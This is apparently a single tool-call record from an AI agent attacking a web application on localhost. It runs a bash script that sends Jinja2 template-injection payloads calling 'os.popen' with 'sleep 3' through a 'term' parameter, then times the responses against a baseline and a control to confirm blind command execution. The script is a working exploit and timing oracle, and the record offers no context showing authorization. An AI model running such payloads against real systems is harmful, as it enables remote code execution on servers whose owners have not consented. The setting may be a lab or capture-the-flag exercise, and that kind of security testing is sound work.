# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"时延盲注: 采集 5 次基线时延, 再发 sleep 3 载荷与 true 负对照, 比较时延差与响应行数","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"set -u\nU=http://127.0.0.1:33074/amortization\ntm() { curl -s -o /dev/null -w '%{time_total}' -G --data-urlencode \"term=$1\" \"$U\"; }\necho '=== baseline term=3 x5 (seconds) ==='\nfor i in 1 2 3 4 5; do printf '%s\\n' \"$(tm '3')\"; done\necho '=== sleep 3 payload x2 ==='\nS=\"(lipsum.__globals__.os.popen('sleep 3').read()|length) or 3\"\nfor i in 1 2; do printf 'sleep3 run%s=%s\\n' \"$i\" \"$(tm \"$S\")\"; done\necho '=== control true x2 ==='\nC=\"(lipsum.__globals__.os.popen('true').read()|length) or 3\"\nfor i in 1 2; do printf 'true run%s=%s\\n' \"$i\" \"$(tm \"$C\")\"; done\necho '=== sleep 0 vs sleep 3 rows/status ==='\nfor p in \"(lipsum.__globals__.os.popen('sleep 0').read()|length) or 3\" \"(lipsum.__globals__.os.popen('sleep 3').read()|length) or 3\"; do\n  curl -s -o /tmp/t.out -w 'status=%{http_code} time=%{time_total} ' -G --data-urlencode \"term=$p\" \"$U\"; echo \"rows=$(grep -c '\u003ctr\u003e' /tmp/t.out || true)\"\ndone","timeout":90},"identifier":"time_blind_measure"}
```

